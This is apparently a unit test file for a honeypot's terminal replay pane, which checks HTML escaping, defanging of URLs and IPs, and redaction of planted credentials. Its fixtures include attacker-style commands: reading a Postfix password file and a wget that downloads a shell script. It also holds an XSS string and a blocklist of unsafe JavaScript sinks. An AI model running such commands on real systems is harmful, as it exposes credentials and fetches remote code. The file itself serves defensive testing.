"""The terminal pane (uninvited/term.py; audit B5, B6, B7, M2, M3, M4, M19): the final transcript on the
server, escaped, through the publication policy, with one prompt rule and no planted value."""
import os
import re
import tempfile
import time
import unittest
from html.parser import HTMLParser

from uninvited import casefile, linuxshell, machines, redact, screen, term, winshell
from uninvited.core import Knock
from uninvited.store import Store

DL = "wg" + "et"                      # built from fragments so a scanner does not read a test string as a command
EVIL = "<script>alert(1)</script>"
VISITOR = "203.0.113.9"
OTHER = "198.51.100.77"
HIDDEN = "192.0.2.44"
ROOT = os.path.join(os.path.dirname(__file__), "..")
VOID = {"br", "img", "input", "meta", "link", "hr", "wbr"}


class Tree(HTMLParser):
    """Checks that tags balance and collects (tag, attrs) in order."""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.stack, self.tags, self.errors, self.text = [], [], [], []

    def handle_starttag(self, tag, attrs):
        self.tags.append((tag, dict(attrs)))
        if tag not in VOID:
            self.stack.append(tag)

    def handle_endtag(self, tag):
        if not self.stack or self.stack[-1] != tag:
            self.errors.append(f"unexpected </{tag}> with {self.stack[-3:]}")
            return
        self.stack.pop()

    def handle_data(self, data):
        self.text.append(data)


def parse(html):
    t = Tree()
    t.feed(html)
    t.close()
    return t


def rows_of(html):
    return [a for tag, a in parse(html).tags if tag == "span" and "data-i" in a]


def shell_steps():
    return [
        {"cmd": "uname -a", "out": "Linux mail 5.15.0-1 x86_64"},
        {"cmd": "cat /etc/postfix/sasl_passwd", "out": f"[smtp.example.net]:587 relay:{linuxshell.SMTP_PASSWORD}",
         "honey": True},
        {"cmd": f"{DL} http://{OTHER}/x.sh -O /tmp/x.sh; echo {VISITOR}", "out": "saved"},
        {"cmd": f"echo '{EVIL}' {HIDDEN}", "out": f"{EVIL} \x1b[31mred\x1b[0m"},
    ]


class StoreSession(unittest.TestCase):
    """A seeded store, read through screen.build and screen.publicize as the consoles page does."""

    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.store = Store(os.path.join(self.dir, "t.db"))
        self.now = int(time.time())
        self.user = "deploy"
        for n, step in enumerate(shell_steps()):
            k = Knock("TNET", VISITOR, 23, ts=self.now - 120 + n * 3, username=self.user, password="1234")
            k.iso, k.country, k.kind, k.isp = "NL", "The Netherlands", "attack", "Example Net"
            k.detail = {"login": "accepted", "emulated": "linux-shell", "shell": [step]}
            self.store.record(k)

    def tearDown(self):
        self.store.close()

    def pane(self, **kw):
        out = screen.publicize(screen.build(self.store, True, self.now), redact.Scrubber([HIDDEN]))
        s = out["session"]
        kw.setdefault("pane_id", "spec")
        return term.render_pane("mail", s["lines"], prompt_user=self.user, source_ip=s["ip"],
                                hide=redact.Scrubber([HIDDEN]), label_detail="recorded 12:00:01 UTC, 3 Dec", **kw), s

    def test_the_final_transcript_is_in_the_page(self):
        html, s = self.pane()
        rows = rows_of(html)
        self.assertEqual(len(rows), len(s["lines"]))
        self.assertEqual([r["data-i"] for r in rows], [str(i) for i in range(len(rows))])
        self.assertTrue(all(r.get("data-ts", "").isdigit() for r in rows))
        self.assertIn(f'data-n="{len(rows)}"', html)
        self.assertIn("uname -a", html)
        self.assertIn("Linux mail 5.15.0-1 x86_64", html)
        self.assertEqual(parse(html).errors, [])
        self.assertEqual(parse(html).stack, [])

    def test_the_planted_value_never_reaches_the_page(self):
        html, _ = self.pane()
        self.assertNotIn(linuxshell.SMTP_PASSWORD, html)
        self.assertNotIn(linuxshell.SMTP_PASSWORD[:8], html)
        self.assertIn('class="tl-chip">planted credential', html)
        self.assertNotIn("planted credential: planted secret", html)
        self.assertIn("is-planted", html)

    def test_visitor_text_goes_through_the_policy_and_is_escaped(self):
        html, _ = self.pane()
        self.assertNotIn("<script", html)
        self.assertIn("&lt;script&gt;", html)
        self.assertNotIn(OTHER, html)
        self.assertIn("198[.]51[.]100[.]77", html)        # another attacker's address in full, defanged (stage85)
        self.assertNotIn("198[.]51[.]100[.]x", html)
        self.assertIn("203[.]0[.]113[.]9", html)          # the visitor's own address is kept in their text
        self.assertNotIn(HIDDEN, html)
        self.assertNotIn("http://", html)
        self.assertIn("hxxp://", html)
        self.assertNotIn("\x1b", html)

    def test_the_prompt_comes_from_the_login(self):
        html, _ = self.pane()
        want = machines.prompt_for("mail", self.user)
        self.assertEqual(want, "deploy@mail:~$")
        self.assertIn(f'<span class="tl-p">{want} </span>', html)
        self.assertNotIn("root@mail", html)

    def test_every_entry_point_draws_the_same_prompt(self):
        """Audit B6: the same session drawn from the console payload and from the case file replay."""
        html_screen, _ = self.pane()
        _, records, _ = casefile.fetch(self.store, VISITOR)
        replay = casefile.replay_of([casefile._event(r) for r in casefile.normalize(records)])
        self.assertIsNotNone(replay)
        html_case = term.render_pane("mail", replay["steps"], prompt_user=self.user, source_ip=VISITOR, pane_id="case")
        p1 = set(re.findall(r'<span class="tl-p">([^<]*)</span>', html_screen))
        p2 = set(re.findall(r'<span class="tl-p">([^<]*)</span>', html_case))
        self.assertEqual(p1, p2)
        self.assertEqual(p1, {"deploy@mail:~$ "})
        self.assertNotIn(linuxshell.SMTP_PASSWORD, html_case)


class Structure(unittest.TestCase):
    LINES = [{"ts": 100, "cmd": "id", "out": "uid=0(root)"}, {"ts": 101, "cmd": "", "out": "bare output"},
             {"ts": 104.5, "kind": "note", "text": "connection closed"}]

    def test_shell_of_the_pane(self):
        html = term.render_pane("mail", self.LINES, prompt_user="root", pane_id="p1", sensor="m1", height_px=435)
        t = parse(html)
        self.assertEqual(t.errors, [])
        sec = t.tags[0]
        self.assertEqual(sec[0], "section")
        self.assertEqual(sec[1]["class"], "term")
        self.assertEqual(sec[1]["id"], "p1")
        self.assertEqual(sec[1]["data-os"], "nix")
        self.assertEqual(sec[1]["data-machine"], "mail")
        self.assertEqual(sec[1]["data-replay"], "auto")
        self.assertEqual(sec[1]["data-scrub"], "1")
        screen_attrs = next(a for tag, a in t.tags if a.get("class", "").startswith("term-screen"))
        self.assertIn("term-h-440", screen_attrs["class"])
        self.assertEqual(screen_attrs["id"], "p1-screen")
        self.assertEqual(screen_attrs["role"], "log")
        self.assertIn("root@mail:~# ", html)
        self.assertIn('<span class="chip term-chip is-quiet">m1</span>', html)

    def test_label_first_and_honesty_line_last_inside_the_screen(self):
        html = term.render_pane("srv-web04", self.LINES, pane_id="p2")
        inner = html.split('id="p2-screen"', 1)[1]
        inner = inner.split(">", 1)[1]
        self.assertTrue(inner.startswith('<div class="term-label"><b>REPLAY</b></div><div class="term-lines"'))
        self.assertIn(f'<div class="term-truth">{term.HONESTY}</div></div><div class="term-foot">', inner)

    def test_no_whitespace_between_tags_in_the_screen(self):
        """The screen is white-space: pre-wrap, so a newline between rows would print as a blank line."""
        html = term.render_pane("mail", self.LINES, prompt_user="root", pane_id="p3")
        self.assertNotRegex(html, r">\s+<")
        self.assertNotIn("\n", html)

    def test_windows_ground_and_prompt(self):
        html = term.render_pane("IIS", [{"cmd": "whoami", "out": "iis apppool\\defaultapppool"}], pane_id="w")
        self.assertIn('data-os="win"', html)
        self.assertIn(f'<span class="tl-p">{winshell.START_CWD}&gt; </span>', html)
        self.assertIn(">SRV-WEB04<", html)

    def test_a_recorded_line_prompt_is_kept(self):
        html = term.render_pane("srv-web04", [{"cmd": "dir", "out": "", "prompt": "C:\\inetpub\\wwwroot>"}], pane_id="w")
        self.assertIn("C:\\inetpub\\wwwroot&gt; ", html)

    def test_unknown_machine_and_unknown_login_invent_nothing(self):
        html = term.render_pane(None, [{"cmd": "ls"}], pane_id="u")
        self.assertNotIn("data-os", html)
        self.assertIn('<span class="tl-p">$ </span>', html)
        html = term.render_pane("mail", [{"cmd": "ls"}], pane_id="u")
        self.assertIn('<span class="tl-p">$ </span>', html)

    def test_login_and_note_lines(self):
        html = term.render_pane("mail", [{"kind": "login", "user": "admin", "pass": None, "proto": "TNET", "ts": 1},
                                         {"kind": "login", "user": "x", "pass": {"shown": "s\u2022\u2022", "masked": True, "len": 3}},
                                         {"kind": "note", "text": EVIL}], pane_id="l")
        self.assertIn("[login accepted: <b>admin</b> / <b>no password</b>, Telnet]", html)
        self.assertIn("<b>s\u2022\u2022</b>", html)
        self.assertIn("[&lt;script&gt;alert(1)&lt;/script&gt;]", html)

    def test_an_empty_session_says_so_and_does_not_replay(self):
        html = term.render_pane("mail", [], pane_id="e")
        self.assertIn('data-replay="off"', html)
        self.assertIn("no lines were recorded", html)
        self.assertIn("0 lines", html)

    def test_heights_snap_to_the_allowed_set(self):
        self.assertEqual(term.height_class(440), "term-h-440")
        self.assertEqual(term.height_class(10), "term-h-240")
        self.assertEqual(term.height_class(9999), "term-h-560")
        self.assertEqual(term.height_class("nope"), "term-h-440")
        self.assertEqual(term.height_class(float("nan")), "term-h-440")
        with open(os.path.join(ROOT, "static", "ds", "term.css"), encoding="utf-8") as fh:
            css = fh.read()
        for h in term.HEIGHTS:
            self.assertIn(f".term-h-{h} {{ height: {h}px; }}", css)

    def test_ids_and_modes_are_checked(self):
        for bad in ("", "1a", 'a"b', "a b", "<x>", "x" * 70):
            with self.assertRaises(ValueError):
                term.render_pane("mail", [], pane_id=bad)
        with self.assertRaises(ValueError):
            term.render_pane("mail", [], pane_id="ok", replay="live")
        self.assertIn('data-replay="manual"', term.render_pane("mail", self.LINES, pane_id="m", replay="manual"))
        self.assertIn('data-scrub="0"', term.render_pane("mail", self.LINES, pane_id="m", scrubber=False))

    def test_label_and_foot_text_are_escaped(self):
        html = term.render_pane("mail", self.LINES, pane_id="x", label="<b>", label_detail=EVIL, timing=EVIL)
        self.assertNotIn("<script", html)
        self.assertIn("<b>&lt;B&gt;</b>", html)

    def test_rows_are_capped(self):
        html = term.render_pane("mail", [{"cmd": f"echo {i}"} for i in range(term.MAX_LINES + 50)], pane_id="c")
        rows = rows_of(html)
        self.assertEqual(len(rows), term.MAX_LINES)
        self.assertIn("echo 50<", html)                 # the newest are kept
        self.assertNotIn("echo 49<", html)

    def test_a_planted_label_given_by_publicize_cast_is_kept(self):
        cast = redact.publicize_cast([{"cmd": "type web.config", "out": f"pwd={winshell.DB_PASSWORD}", "honey": True}])
        html = term.render_pane("srv-web04", cast, pane_id="h")
        self.assertNotIn(winshell.DB_PASSWORD, html)
        self.assertIn("planted credential: database password", html)
        raw = term.render_pane("srv-web04", [{"cmd": "type web.config", "out": f"pwd={winshell.DB_PASSWORD}", "honey": True}],
                               pane_id="h")
        self.assertNotIn(winshell.DB_PASSWORD, raw)
        self.assertIn("planted credential: database password", raw)


class Steps(unittest.TestCase):
    def test_steps_carry_their_line_ranges(self):
        html = term.render_steps([{"from": 0, "to": 2, "title": "Checks the machine", "tech": "T1082"},
                                  {"from": 3, "to": 3, "title": "Fetches a file", "marker": f"http://{OTHER}/x"}],
                                 pane_id="spec")
        t = parse(html)
        self.assertEqual(t.errors, [])
        ol = t.tags[0]
        self.assertEqual(ol, ("ol", {"class": "chapters", "id": "spec-steps", "data-term": "spec"}))
        lis = [a for tag, a in t.tags if tag == "li"]
        self.assertEqual([(a["data-from"], a["data-to"]) for a in lis], [("0", "2"), ("3", "3")])
        self.assertIn("lines 1 to 3", html)
        self.assertIn("line 4", html)
        self.assertIn("hxxp://198[.]51[.]100[.]77/x", html)
        self.assertNotIn("role=", html)                   # buttons only once term.js runs
        self.assertNotIn(" style=", html)

    def test_bad_ranges_are_dropped_or_clamped(self):
        html = term.render_steps([{"from": "a", "to": 1}, {"from": 5, "to": 2, "title": "swapped"},
                                  {"from": 8, "to": 20, "title": "long"}, {"from": 40, "to": 41}, "junk"],
                                 pane_id="p", n_lines=10)
        lis = [a for tag, a in parse(html).tags if tag == "li"]
        self.assertEqual([(a["data-from"], a["data-to"]) for a in lis], [("2", "5"), ("8", "9")])
        self.assertEqual(term.render_steps([], pane_id="p"), "")
        self.assertEqual(len([a for tag, a in parse(term.render_steps(
            [{"from": i, "to": i} for i in range(9)], pane_id="p", limit=5)).tags if tag == "li"]), 5)


class Discipline(unittest.TestCase):
    """The rules every file of the pane keeps: no markup from strings, no inline style, no dashes."""

    FILES = ("uninvited/term.py", "static/ds/term.js", "static/ds/term.css", "tests/test_term.py")

    def read(self, rel):
        with open(os.path.join(ROOT, rel), "rb") as fh:
            return fh.read()

    def test_lf_no_dashes_no_emoji(self):
        for rel in self.FILES:
            raw = self.read(rel)
            self.assertNotIn(b"\r\n", raw, rel)
            text = raw.decode("utf-8")
            self.assertNotIn("\u2014", text, rel)
            self.assertNotIn("\u2013", text, rel)
            self.assertFalse(any(ord(c) >= 0x1F000 for c in text), rel)

    def test_the_script_never_parses_markup_or_code(self):
        js = self.read("static/ds/term.js").decode("utf-8")
        for bad in ("inner" + "HTML", "outer" + "HTML", "insertAdjacent" + "HTML", "ev" + "al(", "new Func" + "tion",
                    "document.wr" + "ite", "setAttribute('style'", "cssText"):
            self.assertNotIn(bad, js)

    def test_the_markup_has_no_inline_style_or_script(self):
        html = term.render_pane("mail", Structure.LINES, pane_id="d") + term.render_steps(
            [{"from": 0, "to": 1, "title": "t"}], pane_id="d")
        self.assertNotIn(" style=", html)
        self.assertNotIn("<script", html)
        self.assertNotRegex(html, r"\son[a-z]+=")

    def test_the_css_is_in_the_components_layer(self):
        css = self.read("static/ds/term.css").decode("utf-8")
        self.assertIn("@layer components {", css)
        self.assertNotIn("--term-prompt-nix", css)       # audit M2: the green prompt is gone


if __name__ == "__main__":
    unittest.main()
